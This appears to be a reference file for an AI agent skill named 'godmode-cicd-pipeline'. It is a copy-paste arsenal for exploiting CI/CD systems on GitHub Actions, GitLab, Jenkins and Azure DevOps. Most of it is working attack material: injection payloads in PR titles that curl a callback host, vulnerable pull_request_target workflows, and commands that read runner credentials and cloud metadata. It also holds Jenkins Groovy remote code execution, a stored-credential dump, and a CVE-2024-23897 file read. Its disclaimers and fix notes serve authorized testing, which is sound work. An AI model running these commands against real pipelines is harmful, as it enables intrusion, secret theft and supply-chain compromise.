# CI/CD Pipeline Arsenal — `godmode-cicd-pipeline`

Exhaustive, copy-paste command set for authorized CI/CD exploitation across GitHub Actions, GitLab CI, Jenkins, and Azure DevOps. `SKILL.md` carries the methodology; this is the long tail. Prove execution with a **benign OAST callback** or a non-reversible secret fingerprint — never real secret exfil, never real deploys/publishes.

Legend: `<org>`, `<repo>`, `<collab>`=your OAST host, `<jenkins>` = fill in.

---

## 1. Enumeration & surface mapping

```bash
# GitHub — toolkit
gato enumerate -t <org>                     # self-hosted runners, secrets, injectable workflows (org)
gato enumerate -r <org>/<repo>
gato search -q 'self-hosted'                 # find self-hosted runners across accessible repos
poutine analyze_repo <org>/<repo>           # OpenSSF CI/CD misconfig + injection
poutine analyze_org <org>
zizmor .github/workflows/                    # static analysis: injection, excessive perms, unpinned actions

# Manual map (GitHub)
ls .github/workflows/ && cat .github/workflows/*.yml
grep -rEn 'pull_request_target|workflow_run|issue_comment|issues|workflow_dispatch|schedule' .github/
grep -rEn 'runs-on:.*self-hosted' .github/
grep -rEn '\$\{\{ *github\.(event|head_ref|base_ref)' .github/      # injection candidates
grep -rEn 'uses: *[^@]+@(v[0-9]+|main|master|latest)' .github/      # mutable-tag action pins
gh api repos/<org>/<repo>/actions/permissions                        # allowed actions policy
gh api repos/<org>/<repo>/actions/runners                           # registered runners

# GitLab
cat .gitlab-ci.yml; grep -rEn 'rules:|when:|CI_|protected' .gitlab-ci.yml
glab ci list 2>/dev/null

# Jenkins
curl -s http://<jenkins>/api/json?pretty=true | head
curl -s http://<jenkins>/whoAmI/ ; curl -s -o /dev/null -w '%{http_code}' http://<jenkins>/script
```

## 2. GitHub Actions — script injection

Injectable untrusted fields (interpolated verbatim into `run:` before the shell runs):
```
github.event.pull_request.title / .body / .head.ref
github.event.issue.title / .body        github.event.comment.body
github.event.review.body                github.head_ref       github.event.pull_request.head.label
github.event.commits[*].message         github.event.pull_request.head.repo.default_branch
```
```yaml
# VULNERABLE sink
- run: echo "PR: ${{ github.event.pull_request.title }}"
```
```bash
# Safe authorized PoC — set the PR title / branch name to a benign callback (no secret theft):
#   a"; curl -s https://<collab>.oast.site/pwn?h=$(hostname); echo "
#   or branch name:  $(curl -s https://<collab>.oast.site/b)
# Fix (report): pass via env: and reference "$TITLE", never inline ${{ }} into run:
```

## 3. GitHub Actions — pwn request (pull_request_target / workflow_run)

```yaml
# VULNERABLE: privileged context + checkout of untrusted PR head + run
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # fork code
      - run: npm ci && npm test                                     # runs attacker scripts WITH secrets
```
Fork-PR payload surfaces (any runs after checkout): `package.json` `preinstall`/`postinstall`, `Makefile` target, `*.gradle`/`build.rs`/`setup.py`, a test file, a `pre-commit` hook, a `.github/actions` composite.
```yaml
# workflow_run artifact-poisoning variant: low-priv pull_request uploads a poisoned artifact,
# a privileged workflow_run job downloads + executes it.
```

## 4. GitHub Actions — cache poisoning

```bash
# Concept: an unprivileged branch writes a cache key a privileged job restores+trusts.
# Poison the cached build output (binary / node_modules) -> executed in the privileged run.
# GitHub restricted post-job cache writes; verify the platform version still allows the path.
gh api repos/<org>/<repo>/actions/caches --paginate | jq '.actions_caches[]|{key,ref}'
```

## 5. Self-hosted runner takeover & persistence

```bash
grep -rn 'runs-on:.*self-hosted' .github/
# After job execution on a self-hosted runner (via any PPE above):
id; hostname; env; ip addr                          # often a non-ephemeral corp-network VM
ls -la /home/*/actions-runner/ ; cat /home/*/actions-runner/.credentials 2>/dev/null
ls /home/*/actions-runner/_work/                    # other repos' checked-out data
# Non-ephemeral runner persistence (GATED, authorized): a backgrounded listener that captures
# subsequent jobs' env/secrets. Prefer a reversible marker + report; recommend JIT/ephemeral runners.
# Internal recon from the runner (hand to godmode-cicd-secrets for OIDC/token theft):
curl -s http://169.254.169.254/latest/meta-data/ 2>/dev/null
```

## 6. Jenkins — RCE & credential dump

```bash
# Unauth reachability
curl -s http://<jenkins>/whoAmI/ ; curl -s http://<jenkins>/script

# Groovy RCE
curl -s -u user:token --data-urlencode 'script=println "id".execute().text' http://<jenkins>/scriptText
# Dump all stored credentials via Groovy (authorized)
curl -s -u user:token --data-urlencode 'script=
import com.cloudbees.plugins.credentials.*
com.cloudbees.plugins.credentials.SystemCredentialsProvider.getInstance().getCredentials().each{println it}
' http://<jenkins>/scriptText
# CLI file read — CVE-2024-23897 (Jenkins < 2.442 / LTS < 2.426.3), verify version first
java -jar jenkins-cli.jar -s http://<jenkins>/ connect-node "@/etc/passwd"
```

## 7. GitLab CI & Azure DevOps

```yaml
# GitLab: fork MR pipeline + loose rules = PPE; protected vars leak to unprotected branches if unscoped
# .gitlab-ci.yml job runs on shared/specific runners with CI/CD variables
test:
  script:
    - env | grep -iE 'CI_|TOKEN|SECRET'       # authorized: inventory, fingerprint only
```
```yaml
# Azure DevOps: "Settable at queue time" vars + pr trigger on public projects = fork-PR execution
# service connections are the high-value secret target
```

## 8. Compromised third-party actions (2025 class)

```bash
# Exposure audit
grep -rEn 'uses: *[^@]+@(v[0-9]+|main|master|latest)' .github/workflows/   # mutable tag = re-tag risk
grep -rEn 'tj-actions/|reviewdog/action-' .github/workflows/                # known-bad set (CVE-2025-30066/30154)
# Resolve a tag to its commit and compare to the advisory's clean SHA:
gh api repos/tj-actions/changed-files/git/refs/tags/v46 --jq '.object.sha'
# Detect the log-dump exfil pattern in run logs (authorized): base64 blob of process memory in output.
```

## 9. Evidence checklist

Per finding record: exact **trigger + workflow file + line**, which secrets/OIDC the context exposes, and the fix (env-pass + quote, no PR-head checkout with secrets, SHA-pin, ephemeral runners). Use an OAST callback or a secret fingerprint (`sha256sum|cut -c1-8`) as proof — never the raw secret, never a real deploy.
